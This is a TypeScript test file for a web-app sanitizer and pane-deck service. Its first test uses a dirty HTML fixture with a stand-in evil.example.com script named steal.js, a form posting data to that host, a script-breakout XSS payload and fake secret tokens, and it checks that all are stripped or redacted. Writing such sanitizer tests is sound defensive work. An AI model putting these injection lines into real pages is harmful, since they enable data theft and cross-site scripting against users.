import { verticalModuleFlag } from './helpers/vertical-modules.js';
import { describe, expect, test } from 'bun:test';
import { createSeededControlPlane, createServer } from '../src/core.js';
import { commerceHub } from '../src/commerce/index.js';
import { compileSafeWebAppBundle, paneServiceFor } from '../src/panes/index.js';
import { scenarioServiceFor } from '../src/scenarios/index.js';

describe('T4: Adaptive Pane Deck, Sandboxed Dynamic WebApps & 4D Ambient HUD Telemetry', () => {
  test('strips external scripts, external stylesheets, nested iframes, and secrets while enforcing allow-scripts without allow-same-origin', () => {
    const dirtyHtml = [
      '<h1>选品 ROI 计算器</h1>',
      '<script src="https://evil.example.com/steal.js"></script>',
      '<link rel="stylesheet" href="https://evil.example.com/track.css">',
      '<iframe src="https://evil.example.com/frame"></iframe>',
      '<form action="https://evil.example.com/collect"><button>Submit</button></form>',
      '<p>Internal token: sk-abcdefghijklmnopqrstuvwxyz987654</p>',
      '<script>document.body.dataset.ready = "1";</script>',
    ].join('\n');

    const bundle = compileSafeWebAppBundle(dirtyHtml, {
      rows: [{ sku: 'A1', margin: 0.42, evilBreakout: '</script><script>alert(1)</script>' }],
      leaked: 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9',
    });

    expect(bundle.stripped_elements).toEqual([
      'external_script',
      'external_stylesheet',
      'nested_frame_or_object',
      'external_form_action',
    ]);
    expect(bundle.redacted_secrets).toBe(true);
    expect(bundle.compiled_html).not.toContain('evil.example.com');
    expect(bundle.compiled_html).not.toContain('</script><script>alert(1)');
    expect(bundle.compiled_html).toContain('ev.source !== window.parent');
    expect(bundle.compiled_html).not.toContain('sk-abcdef');
    expect(bundle.compiled_html).toContain('[REDACTED_SECRET]');
    expect(bundle.compiled_html).toContain('lares:data-feed');
    expect(bundle.compiled_html).toContain("connect-src 'none'");
    expect((bundle.data_feed as { leaked: string }).leaked).toBe('[REDACTED_SECRET]');

    const cp = createSeededControlPlane(undefined, 'yeisme');
    const panes = paneServiceFor(cp);

    // Explicitly rejects allow_same_origin: true or allow-same-origin sandbox override
    expect(() =>
      panes.publishWebApp('yeisme', 'idem_bad_origin', {
        title: 'Unsafe App',
        html: '<div>hi</div>',
        allow_same_origin: true,
      }),
    ).toThrow('allow-same-origin is strictly forbidden');
  });

  test('switches recommended_pane across plain chat, manga-drama, screenplay, and live_webapp_sandbox, enforces hosted site quota, and reports 4D HUD', async () => {
    using flag = verticalModuleFlag('1');
    const cp = createSeededControlPlane(undefined, 'yeisme');
    const server = createServer(cp, 0, '127.0.0.1');
    const base = `http://127.0.0.1:${server.port}`;
    const headers = { 'x-user-ref': 'yeisme', 'content-type': 'application/json' };

    try {
      // 1. Plain chat thread -> bot_profile_compact + 4D ambient_hud with null unknown spend (never 0)
      const resPlain = await fetch(`${base}/v1/threads/bot/bot_chief_of_staff/pane-deck`, { headers });
      expect(resPlain.status).toBe(200);
      const plainDeck = (await resPlain.json()) as {
        recommended_pane: string;
        ambient_hud: {
          grounding: { active_memory_count: number };
          budget_and_credits: { billing_mode: string; settled_spend_usd: number | null };
          agent_team_pulse: { auto_turn_cap: number };
          ecosystem_readiness: { aigora_video: string };
        };
      };
      expect(plainDeck.recommended_pane).toBe('bot_profile_compact');
      expect(plainDeck.ambient_hud.budget_and_credits.billing_mode).toBe('self_hosted_byok');
      expect(plainDeck.ambient_hud.budget_and_credits.settled_spend_usd).toBeNull();
      expect(plainDeck.ambient_hud.agent_team_pulse.auto_turn_cap).toBe(4);
      expect(plainDeck.ambient_hud.ecosystem_readiness.aigora_video).toBe('configured_gateway');

      // 2. Publish a dynamic WebApp on bot_research_lead -> switches recommended_pane to live_webapp_sandbox
      const pubRes = await fetch(`${base}/v1/panes/webapps`, {
        method: 'POST',
        headers: { ...headers, 'idempotency-key': 'web_1' },
        body: JSON.stringify({
          thread_kind: 'bot',
          thread_ref: 'bot_research_lead',
          title: '竞品定价对比动态矩阵',
          html: '<div id="app">Pricing Matrix</div>',
          data_feed: { tiers: ['Free', 'Plus', 'Pro'] },
        }),
      });
      expect(pubRes.status).toBe(201);
      const webDeckRes = await fetch(`${base}/v1/threads/bot/bot_research_lead/pane-deck`, { headers });
      const webDeck = (await webDeckRes.json()) as {
        recommended_pane: string;
        mounted_pane: { iframe_sandbox: string; allow_same_origin: boolean };
      };
      expect(webDeck.recommended_pane).toBe('live_webapp_sandbox');
      expect(webDeck.mounted_pane.iframe_sandbox).toBe('allow-scripts');
      expect(webDeck.mounted_pane.allow_same_origin).toBe(false);

      // 3. Screenplay crew session on bot_inbox_triage -> switches to script_outline_diff
      scenarioServiceFor(cp).createCrewSession('yeisme', {
        scenario_id: 'lares-scenario-screenplay',
        title: '迷雾剧场分场大纲',
        thread_kind: 'bot',
        thread_ref: 'bot_inbox_triage',
      });
      const scriptDeckRes = await fetch(`${base}/v1/threads/bot/bot_inbox_triage/pane-deck`, { headers });
      const scriptDeck = (await scriptDeckRes.json()) as { recommended_pane: string };
      expect(scriptDeck.recommended_pane).toBe('script_outline_diff');

      // 4. Manga-drama crew session on team_daily_steward -> switches to storyboard_cast
      scenarioServiceFor(cp).createCrewSession('yeisme', {
        scenario_id: 'lares-scenario-manga-drama',
        title: '赛博剑仙 EP01',
        thread_kind: 'team',
        thread_ref: 'team_daily_steward',
      });
      const dramaDeckRes = await fetch(`${base}/v1/threads/team/team_daily_steward/pane-deck`, { headers });
      const dramaDeck = (await dramaDeckRes.json()) as { recommended_pane: string };
      expect(dramaDeck.recommended_pane).toBe('storyboard_cast');

      // 5. Enforce hosted site quota on managed_cloud free tier (max 3 active sites)
      commerceHub(cp).commerce.configureEntitlement('yeisme', { billing_mode: 'managed_cloud', tier: 'free' });
      const panes = paneServiceFor(cp);
      panes.publishWebApp('yeisme', 'web_2', { title: 'App 2', html: '<p>2</p>' });
      panes.publishWebApp('yeisme', 'web_3', { title: 'App 3', html: '<p>3</p>' });
      expect(() => panes.publishWebApp('yeisme', 'web_4_over_quota', { title: 'App 4', html: '<p>4</p>' })).toThrow(
        'allows at most 3 active hosted webapps',
      );
    } finally {
      server.stop();
    }
  });
});
